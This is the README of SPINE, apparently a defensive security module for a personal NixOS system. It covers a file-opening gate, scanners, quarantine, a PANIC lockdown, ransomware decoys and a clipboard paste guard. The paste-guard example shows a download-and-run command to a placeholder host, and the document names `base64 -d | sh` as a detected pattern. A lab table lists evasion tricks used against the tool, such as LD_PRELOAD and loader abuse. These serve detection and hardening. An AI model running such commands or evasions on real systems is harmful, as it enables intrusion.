# SPINE-0.8.1 — Security Spine

> The backbone of THORNS: it sees everything that concerns security, grades it, writes it down and reports it. In `HOLD` it also keeps malware from being opened, in `FIX` it locks it away as well, and in `PANIC` it holds the whole computer. SKIN watches the network, NERV the hardware.

## Usage

```bash
SPINE                  # report
SPINE THREATS          # threats        (all books: -n 50)
SPINE ACTIONS          # what was done about them
SPINE FLAWS            # problems of the system itself
SPINE LOG              # all of it, unfiltered
SPINE SHOW 12          # one entry
SPINE ASK 12           # what do 70 other scanners say? (also: ASK <file>)
SPINE STATUS           # is every part running?
sudo SPINE CHANGES     # what changed in /boot and among the things that start by themselves?
sudo SPINE ACCEPT      # that was me (only some: ACCEPT 1 2)
sudo SPINE WATCH       # report everything, stop nothing
sudo SPINE HOLD        # malware cannot be opened (the default)
sudo SPINE FIX         # and what is surely malware goes into quarantine
SPINE PANIC TEST       # what would PANIC stop? Changes nothing
sudo SPINE PANIC       # something is wrong: hold everything (only HOLD ends it)
SPINE PANIC LIVE       # only its screen: what is open, what is held, what it asks
sudo SPINE PANIC OPEN x    # open program x, although nobody can judge some of its files
sudo SPINE PANIC BOOST OFF # read gently, also when nobody uses the computer; undo: ON
sudo SPINE ALLOW 12    # false alarm; undo: DENY 12
sudo SPINE CLEAR 12    # dealt with; all of them: CLEAR ALL
sudo SPINE LOCK x.exe  # no program can open this file any more; without a file: the list
sudo SPINE UNLOCK x.exe    # take that back
SPINE QUARANTINE       # what is locked away
sudo SPINE QUARANTINE 12   # lock it away
sudo SPINE RESTORE 12      # false alarm: put it back and allow it
sudo SPINE DELETE 12       # delete it for good, asks first
sudo SPINE THAW 12         # a frozen program: no attack, let it go on
sudo SPINE END 12          # a frozen program: end it, asks first
```

Upper or lower case makes no difference. Reading needs no `sudo`, changing does.

A restart goes on with the mode that was on before. If that is `WATCH`, every boot reminds you that nothing is stopped.

## Grades

| Grade | Example | Notification |
| --- | --- | --- |
| INFO | Mode changed, the known LKRG false alarm during sleep | None |
| LOW | Unwanted program, test file, script that runs what it downloads | Disappears by itself |
| MEDIUM | Autostart entry changed, phishing, crypto miner, address of a malware site, unclean shutdown | Stays until you close it |
| HIGH | Trojan, password stealer, ransomware, **any virus of unknown type** | Stays, prominent |
| CRITICAL | Attack on the kernel, driver from outside the Nix store, a decoy file was changed | Stays, on top |

The type of a virus is read from the name of its signature (`grade.rs`). A name is only a hint and can be wrong. The old names used by other tools (`notice`, `warn`, `crit`) are accepted.

States in the report: `HELD` cannot be opened right now · `SUSPECT` only suspicious, not blocked · `OPEN` do not rely on a block · `SEEN` an event, not a file · `GONE` the file is not there any more · `JAILED` in quarantine · `DELETED` you deleted it · `FROZEN` a program that stands still and waits for you · `ALLOWED` / `CLEARED` your decision. `HELD` is only shown while the block is **really working**.

## The gate (`spine-gate`)

When a program opens a file in a guarded place, the kernel asks SPINE first (fanotify). SPINE shows the file to its witnesses; if one of them calls it malware, it is not opened. The answer is remembered until the file changes, so every file is examined **once**. New files are examined in the background before anybody opens them, and whoever opens a file during its scan waits for that same scan.

**No file is too big.** Above 25 MB (`programs.spine.maxFileSizeMB`) a file is read in the background as soon as nobody has written to it for a minute, in pieces (see [Big files](#big-files)). Who opens it earlier: a program waits, for two minutes at the most; any other file opens at once and is shut again if something turns up. Found clean, it is not read again for 30 days unless it changes.

- **Guarded places:** `programs.spine.folders` (Downloads and Desktop, with everything below them) and every drive mounted below `/run/media`. A file found to be malware stays blocked when it is moved somewhere else, until the gate restarts.
- **Why not ClamAV's own blocking?** It scans the file from the start at every read: a clean 20 MB file went from 0.005 s to 4 s (23 Dec 2026).
- **It does not freeze the computer.** If the scanner is off, files open at once. A scan that takes longer than 8 s stops holding the program; after three such files in a row nobody waits for a minute. If the gate hangs, systemd kills it after 20 s and the kernel lets everybody continue.

**What it cannot stop:** other folders (except for [locks](#locks)), malware no witness knows. Root can read a blocked file (the scanners run as root) but not run it.

### Locks

`sudo SPINE LOCK <file>` shuts one single file, wherever it lies. It is not moved and not changed; every program that wants to open or start it gets `Operation not permitted`, in every mode, also in `WATCH`. `UNLOCK` takes that back, and a file you have allowed (`ALLOW`) opens as well. Made for VEIN, which finds malware outside the guarded folders and leaves the decision to you.

The lock follows the file, not its name: moving, renaming, `chmod` or writing into it with a program that had it open does not help. The list is in `/var/lib/spine/locked.json` and outlives a restart. Tried live on 29 Dec 2026 with an ordinary user, also across a restart of the gate.

**Not stopped:** root reading it (but not running it), a program that had it open before, deleting it, and the seconds in which the gate itself starts. A copy that was made before is another file.

## Witnesses

SPINE decides, scanners are only witnesses (`witness.rs`). They are asked at the same time. If two of them call the same file malware, the grade goes up one step. What is only suspicious is reported and **never** blocked.

| Witness | Knows | Note |
| --- | --- | --- |
| ClamAV | Viruses, by signature | Looks into archives |
| URLhaus (`urls.rs`) | Addresses that spread malware, inside any file: a script that would download a virus | Does not look into archives (their files are checked once unpacked) |
| YARA (`yara.rs`, `engine.rs`) | Families of malware: a rule describes what they have in common, so it also finds relatives ClamAV has not seen | A sure rule (score 75 and more) blocks, one grade milder than ClamAV; a weaker one or one named `SUSP` only reports |
| SPINE itself (`look.rs`) | Names that lie (`bill.pdf.exe`), scripts that run what they download, that unpack hidden code or that open a shell for somebody outside | Only reports |

### Big files

ClamAV calls every file above 2 GB clean without looking at it, and says so nowhere but in its own manual. On 25 Dec 2026 that were 38 files with 290 GB on THORNS. It also stops looking for a program hidden in another file at 40 MB. So SPINE (`scan.rs`) hands big files over in pieces of 64 MB:

- The pieces overlap by 8 MB, so nothing can hide on the border.
- Programs and archives that lie inside are cut out and shown again on their own, because a signature for a program only fits where the program begins.
- Programs and archives below 2 GB are shown whole as well, so that ClamAV can unpack them.

Tried with files of 3 GB and a harmless mark at the end, across a border, and in a hidden program: ClamAV alone found none of the three, in pieces all three were found.

**Not everything that is read can be judged.** Encrypted files, and packed ones of a kind nobody here can open (game data, installers, disk images), look like noise. From 16 MB on SPINE says so instead of calling them clean. On normal days they open; PANIC keeps them shut and asks. What a program inside them does shows only when it is unpacked, and those files are read again. A signature that needs the whole of a file above 2 GB does not fit either.

**Read once is enough.** What a big file is, clean or closed to everybody, is remembered for 30 days in `/var/lib/spine/clean-big` and `closed-big`, until one byte of it changes. Remembered as closed is not trusted: PANIC still asks. (Until 0.6.7 only the clean ones were written down. On 26 Dec 2026 ClamAV was busy for a quarter of an hour after a restart, with the packed 18.6 GB of a game that a torrent program had open.)

**On normal days a big file is read quietly**, one piece at a time, once nobody has written to it for a minute. If a program waits for it, three at a time. A file that is changed in the middle of it, like a slow download, gets twice as long a rest every time, up to an hour.

### The weekly scan

`spine-scan-all` reads every file of the computer on Sunday, by all witnesses, also games, Steam, Flatpaks, the trash and caches. It only reports. Left out are the Nix store (checked monthly against its own fingerprints), SPINE's quarantine and the lists of malware. Small files are read every week, files above 64 MB that have not changed every 30 days. While you use the computer it reads gently (see [Pace](#how-hard-does-it-push)).

ClamAV used to search the URLhaus list as well. All of its 288,000 entries begin with `http`, and that alone was nine tenths of the scan time; SPINE needs about 0.02 s for 20 MB. The published entries also end with a line break, so ClamAV only noticed an address at the very end of a line and missed `curl http://... | sh` and every link in a web page. SPINE finds it anywhere. Only a 64-bit fingerprint of each address is kept in memory (2.8 MB instead of 28). The list is only downloaded by hand: `rebuild.sh` asks in its update step, or `sudo systemctl start thorns-urlhaus`. SPINE loads a new list within half a minute. `SPINE STATUS` shows its size and age.

### YARA

The rules are the "core" set of [YARA Forge](https://yarahq.github.io), the one chosen for few false alarms: on 23 Dec 2026 none in 29,900 clean files. How much they catch was not measured; most of them are about Windows malware.

- **Download:** about 2 MB, only by hand: `rebuild.sh` takes a new release with an update, or `sudo systemctl start thorns-yara`. A download that is incomplete or does not compile changes nothing.
- **No memory while idle:** the engine (`spine-yara`) starts when the gate asks and ends after a minute without work. Awake it needs about 50 MB. The first file after a pause waits for it (about half a second); what it found clean is remembered until the file or the rules change.
- **Two at a time:** the gate needs no more. `--workers` and `--memory-mb` raise that for a scanner that is in a hurry. Measured on 29 Dec 2026 on another computer with two threads, YARA-X 1.25.0 and 5091 rules: one worker read 57 to 76 MB/s in pieces of 64 MB, two 94 to 189.
- **Locked up:** hostile files are read by a process that has no network, no rights and no view of any folder. The gate hands it the open file, nothing else.
- **An extra opinion:** without rules, or when the engine fails, the other witnesses decide as before and `FLAWS` says so. `SPINE STATUS` shows the rules in use.
- **Updates of YARA-X:** the package build tries the new library with a small rule set, and the rules are compiled again on the first start.

ClamAV's own folder watcher (`clamonacc`) is off since 0.4.1. It covered the same folders, kept no answers and could not see new files before somebody opened them.

## Quarantine

`sudo SPINE QUARANTINE 12` moves a file from the THREATS book to `/var/lib/spine/quarantine/files`, sorted by kind and date. Only root can get in there, so nothing in it can be opened or started. Nothing is lost: `RESTORE` puts it back where it was, with its owner and rights, and `DELETE` is the only command that deletes, after you type `yes`. SPINE never deletes by itself.

**Only the file, or its whole folder?** A virus often comes in a folder that was just unpacked, and the rest of it is worth nothing alone. The folder is taken whole only if **all** of this is true, otherwise only the file:

- It lies directly in a guarded folder (Downloads or Desktop). So never a home folder, never Downloads, Desktop or Documents themselves, never a drive, never a hidden folder, and nothing that contains one of these.
- It was not older than a day when the threat was found.
- Everything in it arrived in one go, without a pause of more than a minute, and nothing in it was edited later. If you put a file of your own in there afterwards, only the virus is taken.
- It is not a project (`.git`, `.hg`, `.svn`) and all of it is on the same disk as SPINE.

`sudo SPINE QUARANTINE 12 FILE` never takes the folder. Files can only be taken from the home folders and from connected drives.

- **Restore:** only #12 is allowed from then on. Other threats that lie in the same folder come back too but stay blocked. Nothing is ever replaced: if the name is taken, the file gets its number (`x (12).exe`); if its folder is gone, it goes to the nearest one that still exists.
- **Power cut or unplugged drive:** the record is on the disk before anything moves, and a file from another drive is removed there only after its copy was checked. SPINE finishes what was interrupted at the next start. Tried on 24 Dec 2026 by killing it about 600 times at random moments: no file was lost.
- **What it does not do:** a program that already runs goes on running. SPINE names it, so you can stop it.

## FIX

`sudo SPINE FIX` does everything `HOLD` does. What is **surely** malware also goes into quarantine by itself, by the same rules as above, and you are told. What was found and blocked before is moved too.

| Found | FIX |
| --- | --- |
| Malware (MEDIUM and worse) in Downloads or Desktop | Moves it |
| Unwanted program (LOW), a file that only mentions the address of a malware site, a guess of ClamAV (`Heuristics`) | Blocks and reports, the file stays |
| Anything on a USB drive | Blocks and reports, the drive is not changed |
| Suspicious (`SUSPECT`), or found only by the weekly scan | Reports |
| A program that rewrites a decoy | Freezes it, see below |

- **It waits:** until nobody writes to the file and nothing in its folder is newer than 10 seconds, so a download or an unpacking can finish. The file is blocked all the time.
- **It stops itself:** after 10 files in an hour. Broken signature lists of other scanners have already quarantined hundreds of good files. It then only blocks, says so, and goes on after another `sudo SPINE FIX`.
- **It costs nothing:** the gate leaves a request in `/run/spine/fix`, systemd starts `spine-fix`, and that ends when it is done. The gate itself still cannot write to your files.

## PANIC

`FIX` is for malware that is about to come in. `PANIC` is for the feeling that something already lives here and nobody knows where. `sudo SPINE PANIC` holds everything where it is, within about a second. Then every file of the computer is read, and what is clean opens again, bit by bit. Nothing is deleted or ended, and nothing is moved without a question (below).

| What | During PANIC |
| --- | --- |
| Who talks to the internet | Written down first, before it is cut |
| Internet | Cut in both directions, also for the system. `localhost` goes on. It comes back with the first program that opens, only for those, and only while the tunnel stands |
| WARP | Keeps its line from the first moment on, so that the tunnel stands when somebody needs it. Nothing can use it: what a program sends into the tunnel is stopped as well |
| Services of THORNS (NERV, the notifications) | Go on, if THORNS has written them down, nobody has changed them, and the program comes from their own package. A name is not enough |
| Programs | Stand still (`SIGSTOP`) and keep their memory. New ones stop before their first step. Each goes on when all of it was read |
| Desktop, terminals, sound | Go on. What you type into a terminal runs, if it comes from THORNS and has no window of its own |
| USB | New devices are refused. Connected ones are switched off, except the system disk, keyboard, mouse, sound, Bluetooth and hubs. A stick is unmounted first; if it is in use, it stays |
| Bluetooth | Paired headphones stay connected, nobody new can pair |
| Windows of stopped programs | Minimised in KDE, and back afterwards |

**Only you end it: `sudo SPINE HOLD`** (or `WATCH`, `FIX`). Programs, internet, USB and windows come back as they were.

### How it opens again

Safety comes first here, comfort does not count. **Nothing is left out** for its size, kind or place. Two rows are read at the same time (`sweep.rs`), and the first one always goes before the second:

1. **Programs that stand still.** Half of the readers begin with Firefox (`programs.spine.panic.first`), the other half with whoever has the least to read, so that nobody waits for Firefox. They read nothing else, and files above 64 MB have readers of their own: a huge one must never keep a program with one small file waiting. The big files of whoever opens next go before those of all others. A program opens when **every** file that belongs to it was read: what it runs and has open, its folders (`~/.config/x`, `~/Games/x` ...), its Flatpak, and its packages in the Nix store, which are compared with the fingerprints Nix has written down (`store.rs`).
2. **Everything else.** What runs right now and what starts by itself, then all other files, the newest first. "New" goes by a time that a program cannot choose.

| What came out | What happens |
| --- | --- |
| Clean | The program goes on, its windows come back, and it may use the internet |
| Something was found, or only looks odd | It stays shut, and PANIC asks. By hand: `SPINE SHOW 12`, then `sudo SPINE ALLOW 12` or `sudo SPINE QUARANTINE 12` |
| A file that is no program mentions the address of a malware site, or a text known from fraud mails (a block list, the cache or history of a browser) | Reported once for a file and what it says, but the program opens |
| Nobody can judge a file (encrypted, packed, a scanner gives up), or a program borrows the name of a part of the desktop | It stays shut, and PANIC asks. By hand: `sudo SPINE PANIC OPEN <program>`. Trust counts for these files as they are now, also next time |
| Its own file was deleted while it ran | It stays shut until PANIC ends |

- **Only what was read goes on.** Another program or script that an open program starts stands still until it was read as well, usually for one or two seconds.
- **Firefox typed into a terminal waits like Firefox from the menu**, and so does a script of your own: the shell says "suspended". `ls`, an editor or `SPINE` run at once, and a command that is not typed (a background loop, a timer) counts like every other program.
- **All visible folders of the home are guarded** meanwhile, not just Downloads and Desktop: a file that was not read yet does not open. The same goes for what a shell runs when it starts (`~/.zshrc`). Touching it puts it first in line. Try again after a moment.
- **How long?** ClamAV manages up to 81 MB a second on THORNS (25 Dec 2026): Firefox a few minutes, a game of 130 GB about half an hour, the whole computer some hours. What was clean and has not changed is not read again (small files for 7 days, big ones for 30), except small files that run or are open right now, that start by themselves, or that are newer than a week.
- **PANIC does not end when everything was read.** You end it.
- If the service that reads is ended or hangs, nothing opens; it starts again and knows what it has read.
- **Clean means: no witness knows it as malware.** A new virus nobody has seen can still open. Do you have a program in mind? Then do not rely on this: end it, or quarantine it, before you leave PANIC. Everything that still stands still goes on when PANIC ends.

### It asks

`sudo SPINE PANIC` turns its terminal into a screen with nothing but values: internet, USB, how far it is, how fast, and a table of what there is to do: what waits for you, the programs that are read or come next, and then the folders of the rest of the disk. What is open is done and only a number; `D` names it. A program that was read and still stays shut becomes a question below the table (`decide.rs`): which files, why, and what to do. Programs with the same files (Firefox and its crash helper) are one question.

| Key | What |
| --- | --- |
| `Y` | Trust these files and open the program |
| `A` | A find: false alarm, allow this exact content |
| `Q` | Into quarantine. The program opens if the rest of it is clean |
| `N` | Keep it shut. Stops the clock |
| `Tab` | The next question; the clock of this one runs on |
| `R` | Ask again about everything that was put off |
| `B`, `D`, `H`, `X` | BOOST on or off, details, end PANIC, close the screen (PANIC goes on) |

- **Every answer needs `Enter`.** A question comes to the front (KDE) and makes a sound, perhaps while you are typing somewhere else. So the keys do nothing for two seconds, and until you have not typed for a second. If the screen is closed, it opens again.
- **No answer within 10 minutes** (`programs.spine.panic.wait`): the files go into quarantine. Nothing is deleted, `sudo SPINE RESTORE 45` brings one back, and PANIC does not ask about it again. The clock runs without the screen, and stands still while the computer sleeps.
- **Not moved by itself:** a file that a program has open at that moment, one that is not in a home folder, and more than 10 files in one PANIC. The program then stays shut, and the table says why.
- An answer counts only for the files that were shown, as they were.
- Without sudo the screen can only be looked at; a key that changes something asks for the password.

### How hard does it push?

| When | Files at the same time |
| --- | --- |
| The first two minutes | Two thirds of the processor: 8 of 12 threads. More was not faster |
| Nobody touches the keyboard or the mouse for a minute | The same, reached in steps |
| You use the computer | A sixth (2 of 12): you should not notice it |
| Your programs have to wait for the processor, or it gets hotter than 95 °C | A sixth |
| `sudo SPINE PANIC BOOST OFF` | A sixth, until `BOOST ON` or the end of PANIC |

The numbers fit themselves to the processor of the computer the disk is plugged into (`pace.rs`). Whatever is being read when it steps back is finished first, that takes a few seconds. All scanners share a part of the processor of their own (`scanners.slice`): if everybody wants it, they get a sixth and you get the rest.

**The keyboard:** SPINE looks whether something moves, nothing else. Which key it was is thrown away unread, and nothing of it is kept.

**What you see:** the screen above. `D` tells step by step what it did, who was talking to the internet, what is frozen and where it comes from, what goes on, every USB device, and what happened since. In a script or a pipe the command prints the same once, the short version last. `SPINE PANIC SHOW` lists every single process. The last 20 reports are in `/var/lib/spine/panic`.

**After a restart it is still on.** It is held before the network comes up, and after the login a terminal with this screen opens by itself. Questions that were put off are asked again. While you log in, scripts of THORNS that start the desktop may run, until the panel has been there for 5 seconds.

**If somebody ends SPINE on purpose**, or makes it crash, nothing opens. What is held is held by the kernel, not by a running program. systemd starts SPINE again after a second, as often as it takes, and a hang ends after 20 seconds. The screen says how often it was ended. If somebody opens the internet, it is cut again within 5 seconds and reported. A program that copies itself all the time to get away is frozen with its whole group. Only programs of people are held, never the login screen.

**No way in any more?**

1. `Ctrl+Alt+F3`, log in, `sudo SPINE HOLD`.
2. If that fails: `sudo spine-panic-open`. This small script needs nothing of SPINE.
3. If nobody can log in: restart, press `e` in GRUB, add `spine.hold` to the end of the line that starts with `linux`, and press `F10`. This boot starts with `HOLD`.

- **What goes on, and why:** neither a name nor a place is enough, both can be had by anybody (`who.rs`). A program has to come from a generation of THORNS, be a part of the desktop, a service that THORNS has written down and nobody has changed, or typed by a hand into a real terminal. And it must not have been told to run or load something else (`kitty +runpy`, `LD_PRELOAD`, `QT_PLUGIN_PATH`). `sudo SPINE PANIC TEST` lists both sides and changes nothing.
- **Before the first step** (`catch.rs`): the kernel asks SPINE about every program that starts. One that lives for a hundredth of a second and starts again and again is stopped like any other. If this service ends, PANIC looks for new programs once a second until it is back.
- **Side effects:** downloads and online games lose their connection. A program in a terminal (`nano`) is shown as suspended; `fg` brings it back afterwards.
- **Nobody gets out without the tunnel.** SKIN tells PANIC every three seconds whether WARP is connected (`/run/skin/tunnel`, `skin.rs`). If it is not, programs open but wait for the internet, and the screen says `WAITS FOR WARP` and why. If SKIN does not answer for a minute, they wait as well. Have you taken the tunnel down yourself (`sudo SKIN SEVER TUN KS`)? Then PANIC respects that, and programs that were read talk without it. The kill switch is never touched. (Until 0.6.8 WARP was cut off as well. On 26 Dec 2026 it did not find its way back, and Firefox was open without a single page.)
- **A mouse or keyboard you plug in now is refused.** Leave PANIC first.
- **Hyprland:** windows are not minimised there, and a question only makes a sound. Do not move the mouse over a stopped one: it does not read that, and after about 1 MB the desktop closes it.
- **What it cannot stop:** programs that run as root (the scanners do too), and a part of the desktop whose memory was taken over before PANIC, without a file. Both are without internet, and `SPINE PANIC SHOW` lists what of yours goes on. Whoever is root can end PANIC like you can.
- **What the scanners do not recognise opens**, also a command of a few words that deletes your files: every word of it is a clean program. Backups are the answer to that, not PANIC.
- **A terminal inside another program** (an editor, a file manager) is a part of that program: during PANIC what you type there waits. Use kitty.
- Hidden folders of the home are read, but not guarded (except code that runs inside a shell, a terminal or the desktop): the desktop needs them and must not wait. A program that begins during PANIC shows only later which ones it uses. If nobody has read them yet it stops again, within about a second, until that is done, and the report names the folder; what it read in that second it has read. Which settings and caches a program uses is remembered for 60 days (`uses.rs`, `/var/lib/spine/uses.json`), and the next time they are read before it opens (up to 1 GB). That only adds something to read: nobody opens because of it, and nobody stays shut because of what somebody has put there, until the program really uses that folder. What nearly all programs share (fonts, `dconf`, the caches of the graphics card) is read early; if the desktop writes to such a file after it was read and clean, it is read once more, at once, but nobody stops for that; if something is found in it, whoever uses the folder stops. For code there is no such exception.
- Off: `programs.spine.panic.enable = false`.

### Attacked by its own author

On 26 Dec 2026 the lock was attacked in a lab with harmless programs that behave like malware of a normal user, about 25 ways. These got through 0.6.6 and are closed since 0.6.7; most of them are unit tests now.

| What it did | Why it got through |
| --- | --- |
| Live for a moment, and be started again and again by a service or a timer | PANIC looked once a second |
| Start a browser or a script language as `session.slice`, or as a service called `plasma-x` | That place counted as the desktop |
| Hand a foreign program to a good one: `ld.so ./x`, `php`, `awk`, a folder of plugins | Only the good one was looked at |
| Call itself `app-firefox@x`, once Firefox was open | The name decided whose part it is |
| Go on as a background loop of a shell, or hold the other end of a terminal and type | It looked like somebody who types |
| Firefox typed into a terminal | Whatever was typed was let through |
| Load a library from `/dev/shm`, with a virus in it | This folder was not read |

Held: ending SPINE six times in a row, a new file in the place of one that was read, services that start with the login, folders swapped for links while a file goes into quarantine, a full disk. It was no proof that there is no way left, only that these are closed.

For 0.6.8 it was tried again, also by a reviewer who had not seen it being written, and with a real browser (28,000 files) next to a program with 18 GB open:

| What happened | Since when |
| --- | --- |
| A second window of a program that was open already used a folder nobody had read, with a virus in it, and went on | 0.6.6, closed in 0.6.8 |
| One packed file in a shared folder kept many programs shut that never touched it | Never released |
| On normal days, a big file in Downloads that some program opened every few seconds was never read, and never blocked | 0.6.2, closed in 0.6.8 |
| Readers for programs were busy with huge files, or stood in a row for something nobody waited for | 0.6.3, closed in 0.6.8 |

## Changes

Malware wants to be there again after a restart. For that it has to leave something behind. `sudo SPINE CHANGES` (`changes.rs`) compares the places where that is possible with what they were, two minutes after every start and once a day.

| Where | Grade | For example |
| --- | --- | --- |
| `/boot` | CRITICAL | The boot loader, its menu, the kernels |
| What runs as root | HIGH | Files in `/etc` that NixOS did not make, `/root/.ssh`, the git hooks of `/etc/nixos` |
| What runs at login | MEDIUM | Autostart, user services, shell files, the menu, widgets, `~/.ssh` |

The whole list is in `modules/security/auditing.nix`, for two watchers at once: CHANGES says **what** is different, auditd says at once **who** did it (only where that does not mean a flood of lines).

- **Told once.** A change is one notification, and then a line on the list until you accept it, or until it is as it was. If it changes again it is told again.
- **`ACCEPT` takes only what `CHANGES` has shown**, exactly like that. If somebody puts a file there while you read, it is not accepted but shown.
- **It sees** new and missing files, content, owner, rights, where a link points to and what lies there, special rights of a program (`setcap`, ACLs), and files nobody can delete (`chattr +i`).
- **NixOS's own work is no change.** Links and copies in `/etc` that are exactly what the running system says do not count, and neither does what an update does to a link into the system, as long as every step of it lies there. A file of NixOS that is **missing** in `/etc` is no change either: the next start brings it back.
- **Kernels** in `/boot/kernels` are compared with their originals in the Nix store, at every check. That matters after a rebuild too: GRUB's installer skips a file that is there already, also a damaged one.
- **A rebuild** takes over what it changed in `/boot` itself. What was different before it, and still is, stays on the list (`spine boot-check`, `spine boot-accept` in `rebuild.sh`).
- **Files above 8 MB** outside of `/boot` are compared by size and time of the last change. Of one place not more than 10,000 files and 256 MB are read, for 10 seconds of work; a place that is fuller than that stays on the list for as long as it is.

**What it cannot do:** the list (`/var/lib/spine/changes-known.json`) lies on the same disk, and whoever is root can rewrite it. If it disappears or is damaged, that is reported. What was there at the very first look counts as known (not a kernel that differs from its original: that is told at once, since 0.8.1). Two checks a day apart do not see a file that came and went in between; auditd does, where it watches.

A reviewer who had not seen it being written attacked it before it was installed (1 Jan 2027) and got through in several ways, closed since and now unit tests: a link into `/proc` that never ends held up the check and the rebuild, any program could keep it waiting by holding the lock of `rebuild.sh`, and a link could lead out of the Nix store and back in without anybody noticing where.

Until 0.7 this was AIDE with a script around it (`thorns-aide`). Tried on 1 Jan 2027, that did not notice a link that pointed somewhere else if both names had the same length, a changed file behind a link, rights given with `setcap`, or `chattr +i`; its `accept` took over files it had never shown, and after a rebuild it took over whatever was in `/boot`.

## Decoys

Ransomware takes every document and picture it finds. Five ordinary looking files wait for it, and nobody else has a reason to change them:

- **Documents:** `Accounts 2025.xlsx`, `Insurance policy.pdf`, `Work contract.docx`
- **Pictures:** `Anniversary.jpg`, `Winter trip.png`

| What happens | Grade |
| --- | --- |
| One is changed, by whatever program | CRITICAL, with the program and how to freeze it |
| Two are deleted or moved within a minute | CRITICAL |
| One is deleted or moved | MEDIUM: was it you? |
| Opened, read, copied | Nothing |

### Frozen programs

In `FIX`, a CRITICAL alarm also **freezes** the program (`SIGSTOP`), with the script it belongs to and everything it started. In `HOLD` and `WATCH` it is only reported. Frozen is not ended: the program keeps its memory, and with some ransomware the key is in there.

- `sudo SPINE THAW 12`: it was no attack. The program goes on as if nothing had happened and is not frozen again.
- `sudo SPINE END 12`: ends it, after you type `yes`. Its files stay where they are.
- **Never frozen:** programs of root or of another user, the desktop, terminals, and the shell you type into. A name is not enough for that: the program has to come from a THORNS generation. These cases are only reported.
- **It can hit your own program:** open a decoy in LibreOffice and save it, and LibreOffice stands still until you thaw it.
- **What it cannot do:** save the files that were encrypted before the first decoy, stop a program that has already ended, or find a part of it that has cut every tie to the rest. Do not log out before you have decided: that wakes frozen programs up.

It is no guarantee: ransomware that skips these files or folders is not seen. The files open normally, are made by `decoys/make.py` and contain nothing private. A missing one comes back at the next login; a file of yours with the same name is never touched. Watching costs nothing while nothing happens. Off: `programs.spine.decoys.enable = false`.

## Pastes

A web page with a fake "I am not a robot" puts a command on the clipboard and has you paste and run it (ClickFix). The gate cannot see that: there is no file, and you are the one who starts it. So SPINE looks at everything that is pasted into **zsh**, in any terminal, before it reaches the command line:

```
SPINE: this paste downloads something and runs it at once
  curl -s https://x.example/i.sh | sh

Paste it anyway? [y/N]
```

It asks when the text would download something and run it at once, unpack hidden code (`base64 -d | sh`), let somebody outside use this computer, or when it hides characters. `y` pastes it, any other key does not. In `WATCH` it only tells. Honest installers do such things too; the question is whether you know where the command comes from, because SPINE cannot tell that.

- The text is read like a shell reads it. What only goes into a file (`tee x <<'EOF'`) or is only printed does not count.
- **Not seen:** what you type yourself, other shells (`bash`, `nix develop`), and the `Alt+F2` window of KDE. A page that wants you to paste something there is the attack itself.
- It is no guarantee: a command can be hidden in more ways than anybody can list.
- Nothing is recorded, and nothing runs until you paste. If SPINE does not answer, the text goes in as always.
- Off: `programs.spine.pasteGuard.enable = false`, for one terminal `zle -A .bracketed-paste bracketed-paste`.

## SPINE ASK

`SPINE ASK 12` asks VirusTotal what about 70 scanners know about a file from the THREATS book; `SPINE ASK <file>` takes any file. **Only the SHA-256 is sent**, never the file, its name or its place, and only when you type the command.

Without a key it prints the address of the result page. With a key the answer appears in the terminal (`sudo SPINE ASK 12`): make a free account on virustotal.com, copy the API key from your profile and put it into `/var/lib/secrets/virustotal.key` (root only, never in this repo). A free key is for private use, 4 questions a minute and 500 a day.

## Flaws

`FLAWS` are not attacks: a service that failed, a kernel update that waits for a reboot, a shutdown that was cut off, a scanner that does not answer. When it is over, SPINE marks the entry as solved and the report no longer shows it; the book keeps it. `sudo SPINE CLEAR 12` works here too. Entries from before 0.3 have no number and are only in the book.

## Light by design

SPINE runs all day, so it has to be small while nothing happens. Nothing is polled that the kernel can announce, and nothing big stays loaded.

| Part | 0.3.1 | 0.4.0 | What changed |
| --- | --- | --- | --- |
| `spined` | 59 MB | below 1 MB | Two `journalctl` ran all day. The kernel log is now read directly; the journal is asked twice a minute (3 ms) |
| `spine-gate` | 31 MB | about 4 MB | Fingerprints instead of addresses; buffers are returned after use |

Measured on THORNS, 23 Dec 2026. YARA (0.4.1) adds nothing while it sleeps, and ClamAV's `clamonacc` (12 MB) is gone.

## The log

One file, `/var/lib/spine/events.jsonl`; the books are views of it. Every line is on the disk the moment it is written. Lines that start with zero bytes after a power cut are still read. Above 10000 lines the oldest are removed, but not those that belong to a book. Allowed files are remembered by content (SHA-256) in `/var/lib/spine/allowed`: change one byte and the permission is gone.

## Files

| File | What |
| --- | --- |
| `default.nix` | Services (`spined`, `spine-gate`, `spine-fix`, `spine-panic-catch`, `spine-panic-scan`, `spine-panic-decide`, `spine-scan-all`, `spine-notify`) and options |
| `yara.nix` | The YARA engine, its rules and their download |
| `decoys.nix`, `decoys/make.py` | The decoy files |
| `source/src/gate.rs`, `lock.rs` | The gate, locks of single files |
| `source/src/witness.rs`, `urls.rs`, `yara.rs`, `look.rs`, `grade.rs` | Witnesses and verdict, address list, YARA, SPINE's own look, grades |
| `source/src/scan.rs`, `memory.rs`, `sweep.rs` | Big files in pieces, what was clean before, reading the whole computer |
| `source/src/pace.rs`, `store.rs`, `uses.rs` | Who is read first and how hard it pushes, packages of the Nix store, which folders a program uses |
| `source/src/engine.rs` | The YARA engine, a process of its own |
| `source/src/decoy.rs`, `freeze.rs`, `ask.rs` | Decoys, freezing, VirusTotal |
| `source/src/quarantine.rs`, `fix.rs` | Quarantine, FIX |
| `source/src/paste.rs`, `paste.nix` | Pastes |
| `source/src/catch.rs`, `who.rs`, `skin.rs` | PANIC: every program before its first step, who may go on unread, and whether the tunnel stands |
| `source/src/panic.rs`, `screen.rs`, `decide.rs`, `panic.nix` | PANIC, what it shows, what it asks, the script that opens everything again |
| `source/src/event.rs` | Log and books |
| `source/src/changes.rs`, `changes.nix` | Changes in `/boot` and among the things that start by themselves |
| `source/src/audit.rs`, `clam.rs`, `lkrg.rs`, `kernel.rs`, `flaws.rs` | Sources of events |
| `source/src/cli.rs`, `notify.rs` | Report and commands, notifications |
| `source/src/lib.rs`, `main.rs` | All parts as a library (`spine_core`, for VEIN), the program |

Tests: `cd source && cargo test` (200 tests).
